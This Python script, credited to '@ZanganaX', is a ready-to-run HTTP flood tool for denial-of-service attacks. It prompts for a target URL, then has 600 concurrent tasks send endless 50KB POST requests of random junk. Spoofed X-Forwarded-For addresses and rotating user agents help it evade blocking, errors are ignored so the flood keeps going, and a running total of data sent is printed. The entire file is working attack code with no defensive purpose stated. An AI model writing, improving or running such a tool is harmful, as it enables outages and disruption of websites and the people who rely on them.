import asyncio
import random
import aiohttp
import os
import sys

# --- @ZanganaX ---
tur1 = input(" -- @ZanganaX\n\n [×] ENTER TARGET URL: ").strip()
if not tur1.startswith("http"):
    tur1 = "https://" + tur1

threads = 600
payload_size_kb = 50  # Increased to 50KB per request for more weight
payload_bytes = payload_size_kb * 1024
sem = asyncio.Semaphore(1000)

# Statistics
total_sent_bytes = 0
request_count = 0

def random_ip():
    return ".".join(str(random.randint(1, 255)) for _ in range(4))

def random_user_agent():
    agents = [
        "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36",
        "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36",
        "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7)"
    ]
    return f"{random.choice(agents)} Chrome/{random.randint(100,122)}.0.0.0 Safari/537.36"

async def send_packet(session, thread_id):
    global total_sent_bytes, request_count
    
    while True:
        # Generate random data for the POST body
        junk_data = os.urandom(payload_bytes)
        
        headers = {
            "User-Agent": random_user_agent(),
            "X-Forwarded-For": random_ip(),
            "Content-Type": "application/octet-stream",
            "Connection": "keep-alive"
        }
        
        try:
            async with sem:
                async with session.post(tur1, data=junk_data, headers=headers) as r:
                    # Read response
                    await r.read() 
                    
                    # Update Stats
                    request_count += 1
                    total_sent_bytes += payload_bytes
                    mb_sent = total_sent_bytes / (1024 * 1024)
                    
                    # Print exact format you requested
                    output = f"\rNumber: {request_count} | Status Code: {r.status} | Sent: {mb_sent:.2f} MB"
                    sys.stdout.write(output)
                    sys.stdout.flush()
                    
        except Exception:
            # If the server starts blocking/dropping, this keeps the script running
            pass

async def main():
    # connector limit allows more simultaneous connections
    connector = aiohttp.TCPConnector(limit=2000, ssl=False)
    timeout = aiohttp.ClientTimeout(total=5)
    async with aiohttp.ClientSession(connector=connector, timeout=timeout) as session:
        tasks = [asyncio.create_task(send_packet(session, i)) for i in range(threads)]
        await asyncio.gather(*tasks)

if __name__ == "__main__":
    print(f"\n>>> TARGET: {tur1}")
    print(f">>> KB PER REQ: {payload_size_kb} KB")
    print(">>> SENDING HEAVY PACKETS... [Ctrl + C to Stop]\n")
    try:
        asyncio.run(main())
    except KeyboardInterrupt:
        print(f"\n\n[×] Stopped. Total Sent: {total_sent_bytes / (1024*1024):.2f} MB")
